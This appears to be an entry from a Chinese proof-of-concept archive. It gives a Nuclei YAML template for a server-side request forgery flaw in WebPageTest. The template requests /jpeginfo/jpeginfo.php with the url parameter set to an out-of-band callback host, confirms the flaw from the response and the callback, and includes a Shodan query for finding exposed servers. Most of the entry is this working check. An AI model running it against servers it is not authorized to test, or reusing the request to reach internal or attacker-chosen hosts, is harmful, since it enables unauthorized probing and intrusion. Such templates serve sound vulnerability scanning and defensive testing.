---
title: 'webpagetest-ssrf: Web Page Test - Server Side Request Forgery (SSRF)'
cve: ''
severity: 高危
type: ''
vendor: webpagetest
product: Web Page Test
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webpagetest-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/yb5AKeYHK7Skg5ALu13mK1iGix11Mpe2qO432Dm_3WsaEtovFRo8ysFgnawTRwr2iBEuIuMmgrFNkWNcDrX8sSqluOpwIvWzkLU_Ct1BORQgxlsIjpcU
references:
- https://www.opensourceforu.com/2022/10/a-serious-open-source-vulnerability-webpagetest-still-persists/
- https://github.com/Henry4E36/POCS/tree/main/WebPageTest
- https://s4e.io/tools/web-page-test-server-side-request-forgery
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery
- https://portswigger.net/web-security/ssrf
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/webpagetest-ssrf.yaml
---

# webpagetest-ssrf: Web Page Test - Server Side Request Forgery (SSRF)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yb5AKeYHK7Skg5ALu13mK1iGix11Mpe2qO432Dm_3WsaEtovFRo8ysFgnawTRwr2iBEuIuMmgrFNkWNcDrX8sSqluOpwIvWzkLU_Ct1BORQgxlsIjpcU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Web Page Test
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Web Page Test is vulnerable to SSRF.

## PoC

```yaml
id: webpagetest-ssrf

info:
  name: Web Page Test - Server Side Request Forgery (SSRF)
  author: pdteam
  severity: high
  description: Web Page Test is vulnerable to SSRF.
  reference:
    - https://thinkloveshare.com/hacking/preauth_remote_code_execution_web_page_test/
    - https://github.com/WPO-Foundation/webpagetest
  classification:
    cpe: cpe:2.3:a:webpagetest:webpagetest:*:*:*:*:*:*:*:*
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    vendor: webpagetest
    product: webpagetest
    shodan-query: title:"WebPageTest"
  tags: ssrf,webpagetest,oast,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jpeginfo/jpeginfo.php?url={{interactsh-url}}"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "File is not a JPEG Image"

      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 490a004630440220484eb1954c120ed3fa00d22042fd9a718a8d3053898c5c2bc221a881eba95eb0022007997df62b25aca2ee1aee2bcdb59a36ea32b84d1cfe16f58f3013e6374fd139:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_webpagetest-ssrf-web-page-test-server-side-request-forgery-ssrf.yaml`](../../pocs/2025/2025_webpagetest-ssrf-web-page-test-server-side-request-forgery-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webpagetest-ssrf.yaml
- https://www.opensourceforu.com/2022/10/a-serious-open-source-vulnerability-webpagetest-still-persists/
- https://github.com/Henry4E36/POCS/tree/main/WebPageTest
- https://s4e.io/tools/web-page-test-server-side-request-forgery
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery
- https://portswigger.net/web-security/ssrf
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/webpagetest-ssrf.yaml
